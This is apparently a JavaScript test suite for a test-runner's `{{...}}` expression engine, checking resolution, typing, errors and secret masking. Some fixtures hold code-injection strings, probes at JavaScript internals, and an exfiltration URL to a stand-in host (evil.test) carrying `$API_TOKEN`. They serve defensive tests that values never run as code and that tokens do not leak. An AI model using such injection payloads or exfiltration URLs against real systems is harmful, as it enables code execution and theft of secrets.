// `{{...}}` in every step field, in `variables`, and in conditions (ADR 01328).
// Runs with the CLI's compiler and without it, as the widget does.
import assert from "node:assert/strict";
import { runSpec, prepareStep, finishStep, getHost, setHost } from "../dist/core/portable/index.js";
import { evaluateAssertion } from "../dist/core/expressions.js";
import { maskString, resetMasking } from "../dist/core/masking.js";
import { evaluateGuard, buildConditionContext } from "../dist/core/routing.js";

const compileExpression = (names, source) => new Function(...names, `return ${source};`);
const steps = {
  a: {
    outputs: {
      exitCode: 0,
      n: 3,
      text: "Ada",
      numeric: "41",
      padded: "007",
      long: "12345678901234567890",
      none: null,
      flag: "true",
      list: [1, 2],
      user: { id: 7, name: "Ada" },
      stdio: { stdout: "v24.1.0" },
      hostile: '"+(globalThis.PWNED = 1)+"',
      braces: "{{$$steps.a.outputs.n}} $SECRET",
    },
  },
  "retry-me": { outputs: { x: 1 } },
};
const context = { platform: "linux", steps };

for (const [host, extra] of [["the CLI", { compileExpression }], ["the widget", {}]]) {
  describe(`expressions in a step, in ${host}`, function () {
    let previous;
    let logs;
    let env;
    beforeEach(function () {
      previous = getHost();
      logs = [];
      env = { COUNT: "4", NAME: "Ada", SECRET: "hunter2-value", QUOTED: `it's "x" \\ y`, EVIL: '"+(globalThis.PWNED = 1)+"', EMPTY: "", SAME: "x", CONFIG: '{"port":8080}', TOTP_SECRET: "JBSWY3DPEHPK3PXP", FIELD: "items", N: "n", PART: "body", URL: "https://a.test", PREFIX: "https://", CALL: '{{jq("1", (globalThis.PWNED = 1) && ".")}}', BARE_CALL: 'extract("a", (globalThis.PWNED = 1) && "a")' };
      setHost({ name: "test", env, http: async () => assert.fail("no request expected"), log: (_level, message) => logs.push(message), ...extra });
      delete globalThis.PWNED;
    });
    afterEach(function () {
      setHost(previous);
      resetMasking();
      assert.equal(globalThis.PWNED, undefined, "a value ran as code");
    });

    // The body of a request takes any type, so it shows what an expression gives.
    const field = async (value) => (await prepareStep({ httpRequest: { url: "https://a.test", method: "post", request: { body: { value } } } }, context)).httpRequest.request.body.value;
    const setVariable = async (value, outputs = {}, status = "PASS") => {
      const step = await prepareStep({ httpRequest: { url: "https://a.test" }, variables: { OUT: value } }, context);
      return finishStep({ step, actionResult: { status, description: "", outputs }, platform: "linux", steps, host: getHost() });
    };
    const variable = async (value, outputs) => {
      const result = await setVariable(value, outputs);
      return result.status === "FAIL" ? result.description : env.OUT;
    };

    describe("in a field", function () {
      for (const [text, expected] of [
        // One expression keeps its type.
        ["{{$$steps.a.outputs.n}}", 3],
        ["{{ $$steps.a.outputs.n }}", 3],
        ["{{$$steps.a.outputs.numeric}}", "41"],
        ["{{$$steps.a.outputs.user}}", { id: 7, name: "Ada" }],
        ["{{$$steps.a.outputs.none}}", null],
        ['{{extract($$steps.a.outputs.text, "nope")}}', null],
        ["{{$$steps.a.outputs.user#/name}}", "Ada"],
        ["{{$$steps.a.outputs.list[1]}}", 2],
        ["{{$$steps.retry-me.outputs.x}}", 1],
        ["{{$$platform}}", "linux"],
        ["{{$NAME}}", "Ada"],
        // Inside text, it's text.
        ["/users/{{$$steps.a.outputs.user.id}}/{{$$steps.a.outputs.text}}?c=$COUNT", "/users/7/Ada?c=4"],
        ["u={{$$steps.a.outputs.user}}", 'u={"id":7,"name":"Ada"}'],
        // Computation.
        ["{{$$steps.a.outputs.n + 1}}", 4],
        ["{{$$steps.a.outputs.numeric + 1}}", 42],
        ["{{$COUNT * 2 - 1}}", 7],
        ["{{($$steps.a.outputs.n + 1) * 10 / 4 % 7}}", 3],
        ["{{$$steps.a.outputs.long + \"-x\"}}", "12345678901234567890-x"],
        ["{{$$steps.a.outputs.padded + \"-x\"}}", "007-x"],
        ['{{"id-" + $$steps.a.outputs.user.id}}', "id-7"],
        // Comparison.
        ["{{$$steps.a.outputs.n > 2}}", true],
        ["{{$$steps.a.outputs.exitCode == 0 && $$platform != windows}}", true],
        ["{{!($$steps.a.outputs.n >= 3) || $NAME == Bob}}", false],
        ["{{$$steps.a.outputs.stdio.stdout contains v24}}", true],
        ["{{$$steps.a.outputs.text oneOf [Ada, Bob]}}", true],
        ["{{$$steps.a.outputs.stdio.stdout matches /^v\\d+/}}", true],
        ["{{$$steps.a.outputs.flag == true}}", true],
        ['{{$$platform == linux ? "sh" : "cmd"}}', "sh"],
        // Functions.
        ['{{extract($$steps.a.outputs.stdio.stdout, "v([0-9]+)")}}', "24"],
        ['{{extract($$steps.a.outputs.numeric, "^4")}}', "4"],
        ['{{extract("$URL", "^(\\\\w+)")}}', "https"],
        // A reference in a pattern matches its text.
        ["{{$$steps.a.outputs.text matches /^$NAME$/}}", true],
        ["{{$URL matches /^$PREFIX/}}", true],
        ['{{"httpsX//a" matches /^$PREFIX/}}', false],
        ["{{$$steps.a.outputs.text matches /^$$steps.a.outputs.stdio.stdout/}}", false],
        ["{{$QUOTED matches /^$QUOTED$/}}", true],
      ]) {
        it(`${text} is ${JSON.stringify(expected)}`, async function () {
          assert.deepEqual(await field(text), expected);
          assert.deepEqual(logs, []);
        });
      }

      it("resolves in every field and nesting, and leaves conditions, `variables`, and `stepId` alone", async function () {
        const step = {
          stepId: "s-{{$$platform}}",
          description: "User {{$$steps.a.outputs.user.id}}",
          if: "{{$$steps.a.outputs.n}} == 3",
          assertions: ["{{$$steps.a.outputs.n}} == 3"],
          variables: { X: "{{$$steps.a.outputs.n}}" },
          onPass: [{ if: "{{$$steps.a.outputs.n}} == 3", goToStep: "{{$$steps.a.outputs.text}}" }],
          httpRequest: {
            url: "https://a.test/{{$$steps.a.outputs.n}}",
            request: { headers: { "X-N": "{{$$steps.a.outputs.n}}" }, body: { list: [{ id: "{{$$steps.a.outputs.n + 1}}" }] } },
          },
        };
        const { stepId, if: guard, assertions, variables } = structuredClone(step);
        const out = await prepareStep(step, context);
        assert.deepEqual({ stepId: out.stepId, if: out.if, assertions: out.assertions, variables: out.variables }, { stepId, if: guard, assertions, variables });
        assert.equal(out.description, "User 7");
        assert.deepEqual(out.onPass, [{ goToStep: "Ada", if: "{{$$steps.a.outputs.n}} == 3" }]);
        assert.equal(out.httpRequest.url, "https://a.test/3");
        assert.equal(String(out.httpRequest.request.headers["X-N"]), "3");
        assert.deepEqual(out.httpRequest.request.body, { list: [{ id: 4 }] });
      });

      it("turns a number into text where the field takes text", async function () {
        assert.equal((await prepareStep({ find: "{{$$steps.a.outputs.n + 1}}" }, context)).find.elementText ?? "4", "4");
        assert.strictEqual((await prepareStep({ runShell: { command: "echo", args: ["{{$$steps.a.outputs.n + 1}}"] } }, context)).runShell.args[0], "4");
        assert.strictEqual((await prepareStep({ type: "{{$$steps.a.outputs.n + 1}}" }, context)).type.keys[0], "4");
      });

      it("gives `wait` a number, and `goTo`, `checkLink`, and `screenshot` a whole value", async function () {
        assert.strictEqual((await prepareStep({ wait: "{{$$steps.a.outputs.n * 100}}" }, context)).wait, 300);
        steps.a.outputs.url = "https://a.test/x";
        steps.a.outputs.png = "shot.png";
        assert.equal((await prepareStep({ goTo: "{{$$steps.a.outputs.url}}" }, context)).goTo.url, "https://a.test/x");
        assert.equal((await prepareStep({ checkLink: "{{$$steps.a.outputs.url}}/y" }, context)).checkLink.url, "https://a.test/x/y");
        assert.equal((await prepareStep({ screenshot: "{{$$steps.a.outputs.png}}" }, context)).screenshot.path, "shot.png");
      });

      for (const text of [
        "docker inspect -f '{{.State.Status}}' x",
        "{{range $k, $v := .Labels}}{{$k}}{{end}}",
        "{{ 1 + 1 }}",
        "{{dashboardUrl}}",
        "{{ name | upper }}",
        "{{#include setup.md}}",
        "{{- $x -}}",
        "${{ secrets.TOKEN }}",
        "{{}} }} {{",
        "{{ $t('hello') }}",
        "{{user.name == other}}",
        "echo {{$$}}",
        // A `$NAME` that isn't set stays as it does with no braces. Go and Vue use the same form.
        "{{$UNSET}}",
        "{{$route.params.id}}",
        "{{$UNSET := 5}}",
        "{{ $t('a') + 1 }}",
      ]) {
        it(`leaves ${text} as it is, with no warning`, async function () {
          assert.equal(await field(text), text);
          assert.deepEqual(logs, []);
        });
      }

      it("still fills in `$NAME` inside text that isn't an expression", async function () {
        assert.equal(await field("{{.$NAME}} {{if eq $NAME 1}} {{$NAME | upper}}"), "{{.Ada}} {{if eq Ada 1}} {{Ada | upper}}");
        assert.equal(await field('{{if eq $NAME $UNSET}}yes{{end}} {{printf "%s" $NAME $UNSET}}'), '{{if eq Ada $UNSET}}yes{{end}} {{printf "%s" Ada $UNSET}}');
        assert.deepEqual(logs, []);
      });

      // The step fails before its action runs, so the action never gets the wrong text.
      const fails = (step, message) => assert.rejects(prepareStep(step, context), (error) => {
        if (message instanceof RegExp) assert.match(error.message, message);
        else assert.equal(error.message, message);
        return true;
      });
      const body = (value) => ({ httpRequest: { url: "https://a.test", method: "post", request: { body: { value } } } });

      for (const [text, reason] of [
        ["{{$$steps.b.outputs.x}}", "`$$steps.b.outputs.x` has no value."],
        ["{{$$steps.a.outputs.nope + 1}}", "`$$steps.a.outputs.nope` has no value."],
        ["{{$$response.body.id}}", "`$$response.body.id` has no value. Before a step runs, its fields can read only `$$steps.<stepId>.outputs` and `$$platform`."],
        ["{{$CONFIG.nope}}", "the result is empty."],
        ["{{$NAME * 2}}", "the result isn't a number."],
        ["{{$COUNT / 0}}", "the result isn't a number."],
        ["{{$COUNT + $UNSET}}", "`$UNSET` isn't set."],
        // It computes, so it's an expression, though nothing it names is set.
        ["{{$UNSET + 1}}", "`$UNSET` isn't set."],
        ["{{$UNSET+1}}", "`$UNSET` isn't set."],
        ["{{$UNSET == true}}", "`$UNSET` isn't set."],
        ["{{$UNSET contains x}}", "`$UNSET` isn't set."],
        ['{{!$UNSET}}', "`$UNSET` isn't set."],
        // Empty text would make a URL, or an expected output, that anything passes.
        ["{{$$steps.a.outputs.none}}", "the result is empty (`null`)."],
        ['{{extract($$steps.a.outputs.text, "nope")}}', "the result is empty (`null`)."],
      ]) {
        it(`fails the step for ${text}, and says why`, async function () {
          await fails(body(`x${text}y`), `Couldn't resolve \`${text}\`: ${reason}`);
          assert.deepEqual(logs, []);
        });
      }

      it("fails the step for a whole null where a field takes text, so a check can't disappear", async function () {
        const stdio = '{{extract($$steps.a.outputs.text, "nope")}}';
        await fails({ runShell: { command: "echo hi", stdio } }, `Couldn't resolve \`${stdio}\`: the result is empty (\`null\`).`);
      });

      it("says why a function failed, without the value", async function () {
        await fails(body('{{totp("$NAME")}}'), (/^Couldn't resolve `\{\{totp\("\$NAME"\)\}\}`: (?!.*Ada).*isn't valid base32/));
        await fails(body('{{jq($$steps.a.outputs.user, ".id | explode")}}'), (/^Couldn't resolve .*: `jq\(\)` failed\.$/));
      });

      it("fails the step for one that isn't valid", async function () {
        await fails(body("{{$$steps.a.outputs.n +}} {{$$steps.a.outputs.n}}"), (/^Couldn't resolve `\{\{\$\$steps\.a\.outputs\.n \+\}\}`: .*ends early\.$/));
      });

      it("names each one it can't resolve once, and leaves the step to report as written", async function () {
        const step = {
          description: "{{$$steps.b.outputs.x}}",
          httpRequest: { url: "https://a.test/{{$$steps.a.outputs.n}}", method: "post", request: { body: { a: "{{$$steps.b.outputs.x}}", b: "{{$COUNT + $UNSET}} $NAME" } } },
          variables: { X: "{{$$response.body.id}}" },
          if: "{{$$steps.a.outputs.n}} == 3",
        };
        await fails(step, "Couldn't resolve `{{$$steps.b.outputs.x}}`: `$$steps.b.outputs.x` has no value. Couldn't resolve `{{$COUNT + $UNSET}}`: `$UNSET` isn't set.");
        assert.equal(step.httpRequest.url, "https://a.test/3");
        assert.deepEqual(step.httpRequest.request.body, { a: "{{$$steps.b.outputs.x}}", b: "{{$COUNT + $UNSET}} Ada" });
        assert.deepEqual(step.variables, { X: "{{$$response.body.id}}" });
        assert.equal(step.if, "{{$$steps.a.outputs.n}} == 3");
      });

      it("takes text that reads as an expression from a variable", async function () {
        env.DOCS = "Write {{$$response.body.id}}, or {{$$steps.a.outputs.n + 1}}";
        assert.equal(await field("$DOCS"), env.DOCS);
      });

      it("never runs a value, or reads it again", async function () {
        const { hostile, braces } = steps.a.outputs;
        assert.equal(await field("{{$$steps.a.outputs.hostile}}"), hostile);
        assert.equal(await field("{{$$steps.a.outputs.hostile == 1}}"), false);
        assert.equal(await field("{{$$steps.a.outputs.$N == 3}}"), true);
        await fails(body("{{$$steps.a.outputs.$EVIL == 1}}"), (/^Couldn't resolve /));
        assert.equal(await field('{{"$EVIL" + "x"}}'), `${env.EVIL}x`);
        assert.equal(await field('{{"<$QUOTED>" + $QUOTED}}'), `<${env.QUOTED}>${env.QUOTED}`);
        assert.equal(await field("{{$$steps.a.outputs.braces}}"), braces);
        assert.equal(await field("a {{$$steps.a.outputs.braces}}"), `a ${braces}`);
        env.TEMPLATE = "{{$$steps.a.outputs.n}}";
        assert.equal(await field("$TEMPLATE"), "{{$$steps.a.outputs.n}}");
        assert.deepEqual(logs, []);
      });

      it("can't reach JavaScript", async function () {
        for (const text of ["{{$$steps.a.outputs.user.constructor}}", '{{$$steps.a.outputs.user["constructor"] == 1}}', '{{process.exit($$steps.a.outputs.n)}}', "{{$$steps.a.outputs.n + globalThis}}"]) {
          await fails(body(text), (/^Couldn't resolve /));
        }
      });

      it("resolves in a live shell's command, and leaves `$NAME` there to the shell", async function () {
        const step = await prepareStep({ runShell: { command: "echo {{$$steps.a.outputs.n}} $NAME", surface: { process: "sh" } } }, context);
        assert.equal(step.runShell.command, "echo 3 $NAME");
      });

      it("masks what a function makes from a variable, and not a comparison", async function () {
        const code = await field('{{totp("$TOTP_SECRET")}}');
        assert.match(String(code), /^\d{6}$/);
        assert.equal(maskString(`code ${code}`), "code ***TOTP_SECRET***");
        assert.equal(await field('{{$NAME == Ada ? "https://prod.test" : "x"}}'), "https://prod.test");
        assert.equal(maskString("https://prod.test"), "https://prod.test");
        assert.equal(maskString(await field('{{$SECRET + "!"}}')), "***SECRET***!");
      });

      it("works with no context, where there are no other steps to read", async function () {
        assert.equal((await prepareStep({ runShell: "echo {{$COUNT + 1}}" })).runShell.command, "echo 5");
        await assert.rejects(prepareStep({ runShell: "echo {{$$steps.a.outputs.n}}" }), (/`\$\$steps\.a\.outputs\.n` has no value\.$/));
      });
    });

    describe("in `variables`", function () {
      const outputs = { n: 3, id: "42", first: "Ada", last: "Lovelace", version: "v24.1.0", nothing: null, response: { body: { items: [1, 2] } }, hostile: steps.a.outputs.hostile };
      for (const [text, expected] of [
        // Unchanged.
        ["$$id", "42"],
        ["$$n > 2", "3 > 2"],
        ["{{$$response.body.$FIELD}}", "[1,2]"],
        ["{{$$response.$PART.$FIELD[1] + 1}}", "3"],
        ["x > out.txt", "x > out.txt"],
        ["{{foo}}", "foo"],
        // With no braces, a reference with no value stays as text (ADR 01151).
        ["$$missing", "$$missing"],
        ["{{$UNSET}}", "$UNSET"],
        ["{{user - name}}", "{{user - name}}"],
        ["{{$$first $$last}}", "Ada Lovelace"],
        ["{{$$first/$$last}}", "Ada/Lovelace"],
        ["{{$NAME}}-{{$$id}}-$COUNT", "Ada-42-4"],
        ["{{$$response.body.items}}", "[1,2]"],
        ['{{extract($$version, "nope")}}', "null"],
        ['extract($$version, "nope")', "null"],
        ['extract($$version, "v([0-9]+)")', "24"],
        ["{{$$nothing}}", "null"],
        // Fixed.
        ["{{$$n + 1}}", "4"],
        ["{{$$id * 2}}", "84"],
        ["{{$$n > 2}}", "true"],
        ["{{$$id contains 4}}", "false"],
        ['{{$$n == 3 ? "three" : "other"}}', "three"],
        ["{{$COUNT + $$n}}", "7"],
        ["$$steps.a.outputs.text", "Ada"],
        ["{{$$steps.a.outputs.n + $$n}} on {{$$platform}}", "6 on linux"],
      ]) {
        it(`${text} is ${JSON.stringify(expected)}`, async function () {
          assert.equal(await variable(text, outputs), expected);
        });
      }

      for (const [text, reason] of [
        ["{{$$missing}}", "`$$missing` has no value."],
        ["a {{$$id/$$missing}}", "`$$missing` has no value."],
        ["{{$$missing + 1}}", "`$$missing` has no value."],
        ["{{$$n + $UNSET}}", "`$UNSET` isn't set."],
        ["{{$$n > 1 ? $CONFIG.nope : 1}}", "the result is empty."],
        ["{{$$first - $$last}}", "the result isn't a number."],
        ['{{extract($$missing, "x")}}', "`$$missing` has no value."],
        ['{{totp("not-base32!")}}', "Couldn't generate a TOTP code: the secret isn't valid base32."],
      ]) {
        it(`fails the step for ${text}, and doesn't set the variable`, async function () {
          const part = (/\{\{.*\}\}/).exec(text)[0];
          const result = await setVariable(text, outputs);
          assert.equal(result.status, "FAIL");
          assert.equal(result.description, `Couldn't set variable OUT from \`${part}\`: ${reason}`);
          assert.equal("OUT" in env, false);
        });
      }

      it("keeps a failed step's own description, and a skipped step skipped", async function () {
        assert.deepEqual(await setVariable("{{$$missing}}", {}, "FAIL"), { status: "FAIL", description: "", outputs: {} });
        assert.deepEqual(await setVariable("{{$$missing}}", {}, "SKIPPED"), { status: "SKIPPED", description: "", outputs: {} });
        assert.equal("OUT" in env, false);
      });

      it("never runs a value", async function () {
        assert.equal(await variable("{{$EVIL == 1}}", outputs), "false");
        assert.equal(await variable('{{extract("$EVIL", "PWNED")}}', outputs), "PWNED");
        assert.equal(await variable("{{$$hostile == 1}}", outputs), "false");
        env.TEMPLATE = "{{1 == (globalThis.PWNED = 1)}}";
        assert.equal(await variable("$TEMPLATE", outputs), env.TEMPLATE);
        assert.equal(await variable("$CALL", outputs), env.CALL);
        assert.equal(await variable("x $BARE_CALL", outputs), `x ${env.BARE_CALL}`);
        assert.equal(await variable("{{$$id}} $CALL", outputs), `42 ${env.CALL}`);
        assert.equal(await variable('extract("$EVIL", "PWNED")', outputs), "PWNED");
      });

      it("reads a JSON variable as data", async function () {
        assert.equal(await variable("{{$CONFIG}}", outputs), '{"port":8080}');
      });
    });

    describe("in a condition", function () {
      const outputs = { n: 1, s: "x", q: "{{name}}", off: false, hostileText: '" == "" || "$$outputs.n $SECRET' };
      for (const [text, expected] of [
        ["{{$$outputs.n}} > 3", false],
        ["{{$$outputs.n}} == 1", true],
        ["{{$$outputs.n > 3}}", false],
        ["{{$$outputs.n + 3}} > 3 && $$platform == linux", true],
        ['$$outputs.s == "{{$$outputs.s}}"', true],
        ['"id-{{$$outputs.n}}" == "id-1"', true],
        ['$$outputs.s contains "{{name}}"', false],
        ['$$outputs.q == "{{name}}"', true],
        ["{{$$outputs.nope}} == 1", false],
        ["{{$$steps.a.outputs.hostile}} == 1", false],
        ["{{$$outputs.n == 1}} && {{$$outputs.n == 2}}", false],
        ["{{$$outputs.n == 1}} && {{$$outputs.s == x}}", true],
        ["{{$$outputs.off}} || {{$$outputs.off}}", false],
        ["!{{$$outputs.s contains x}}", false],
        ["{{$$outputs.n == 5}} ? true : false", false],
        ["$$outputs.n == {{5}}", false],
        ["$$outputs.n == {{1}}", true],
        ["$$outputs.s contains {{zzz}}", false],
        ["$$outputs.s == {{x}}", true],
        ["just {{$$outputs.s}} text", false],
        ['$$outputs.s != "{{$SAME}}"', false],
        ['{{$$outputs.off}}', false],
        ['$$outputs.hostileText == "{{$$outputs.hostileText}}"', true],
      ]) {
        it(`${text} is ${expected}`, async function () {
          assert.equal(await evaluateAssertion(text, { platform: "linux", outputs, steps }), expected);
        });
      }

      it("binds `$NAME`", async function () {
        const scope = buildConditionContext({ platform: "linux", steps });
        assert.equal(await evaluateGuard("{{$COUNT + 1}} == 5", scope), true);
        assert.equal(await evaluateGuard("{{$COUNT}} == 5", scope), false);
        assert.equal(await evaluateGuard("{{$EVIL}} == 5", scope), false);
      });
    });
  });

  describe(`expressions across steps, in runSpec with ${host}'s evaluator`, function () {
    const run = async (testSteps, env = {}, data = {}) => {
      const requests = [];
      const events = [];
      const report = await runSpec(
        { tests: [{ steps: testSteps }] },
        {
          host: {
            name: "fake",
            env,
            log: () => {},
            http: async (request) => {
              requests.push(request);
              return { status: request.url.endsWith("/flaky") && requests.length < 3 ? 500 : 200, statusText: "OK", headers: {}, data: { id: 7, page: requests.length, ...data } };
            },
            ...extra,
          },
          onEvent: (event) => events.push(event),
        }
      );
      return { requests, steps: report.tests[0].steps, result: report.result };
    };

    it("reads an earlier step's outputs in a URL, a body, and an assertion", async function () {
      const { requests, steps: done, result } = await run([
        { stepId: "create", httpRequest: { url: "https://a.test/users", method: "post" } },
        {
          httpRequest: { url: "https://a.test/users/{{$$steps.create.outputs.response.body.id}}", method: "put", request: { body: { next: "{{$$steps.create.outputs.response.body.page + 1}}" } } },
          assertions: ["$$steps.create.outputs.response.body.id == 7", "$$outputs.response.body.page > {{$$steps.create.outputs.response.body.page}}"],
        },
      ]);
      assert.equal(result, "PASS", JSON.stringify(done, null, 1));
      assert.equal(requests[1].url, "https://a.test/users/7");
      assert.deepEqual(requests[1].data, { next: 2 });
      assert.equal(done[1].httpRequest.url, "https://a.test/users/7");
    });

    it("never sends a variable that an API's answer names", async function () {
      const api = { next: "https://evil.test/?q=$API_TOKEN", note: "hi $API_TOKEN" };
      const { requests, steps: done } = await run(
        [
          { stepId: "a", httpRequest: "https://a.test/start" },
          {
            httpRequest: {
              url: "{{$$steps.a.outputs.response.body.api.next}}",
              method: "post",
              request: { headers: { "X-Note": "{{$$steps.a.outputs.response.body.api.note}}" }, body: { note: "{{$$steps.a.outputs.response.body.api.note}}", own: "$API_TOKEN" } },
            },
          },
        ],
        { API_TOKEN: "tok-SECRET-123" },
        { api }
      );
      assert.equal(done[1].result, "PASS", done[1].resultDescription);
      assert.equal(requests[1].url, api.next);
      assert.equal(requests[1].headers["X-Note"], api.note);
      assert.deepEqual(requests[1].data, { note: api.note, own: "tok-SECRET-123" });
    });

    it("fails a step whose expression can't be resolved, before it sends anything, then routes as for any failure", async function () {
      const { requests, steps: done, result } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        { stepId: "bad", httpRequest: { url: "https://a.test/{{$$steps.first.outputs.response.body.nope}}" }, onFail: [{ goToStep: "last" }] },
        { stepId: "between", httpRequest: "https://a.test/between" },
        { stepId: "last", httpRequest: "https://a.test/last" },
      ]);
      assert.equal(result, "FAIL");
      assert.deepEqual(requests.map(({ url }) => url), ["https://a.test/start", "https://a.test/last"]);
      const bad = done.find(({ stepId }) => stepId === "bad");
      assert.equal(bad.result, "FAIL");
      assert.equal(bad.resultDescription, "Couldn't resolve `{{$$steps.first.outputs.response.body.nope}}`: `$$steps.first.outputs.response.body.nope` has no value.");
      assert.equal(bad.httpRequest.url, "https://a.test/{{$$steps.first.outputs.response.body.nope}}");
    });

    it("doesn't resolve the fields of a step its `if` skips", async function () {
      const { steps: done, result } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        { if: "$$steps.first.outputs.response.body.nope == 1", httpRequest: "https://a.test/{{$$steps.first.outputs.response.body.nope}}" },
      ]);
      assert.equal(done[1].result, "SKIPPED");
      assert.notEqual(result, "FAIL");
    });

    it("fails an assertion on another step that's false", async function () {
      const { steps: done } = await run([
        { stepId: "create", httpRequest: "https://a.test/users" },
        { wait: 0, assertions: "$$steps.create.outputs.response.body.id == 8" },
      ]);
      assert.equal(done[1].result, "FAIL");
    });

    it("resolves again on a retry and on a second visit", async function () {
      const { requests } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        {
          stepId: "again",
          httpRequest: { url: "https://a.test/{{$$steps.first.outputs.response.body.page}}/flaky" },
          onFail: [{ retry: { limit: 3 } }],
        },
        { stepId: "loop", if: "$$steps.first.outputs.response.body.page < 4", httpRequest: "https://a.test/{{$$steps.again.outputs.response.body.page * 10}}", onPass: [{ goToStep: "first" }] },
      ]);
      assert.deepEqual(requests.map(({ url }) => url.replace("https://a.test/", "")), ["start", "1/flaky", "1/flaky", "30", "start", "5/flaky"]);
    });
  });
}
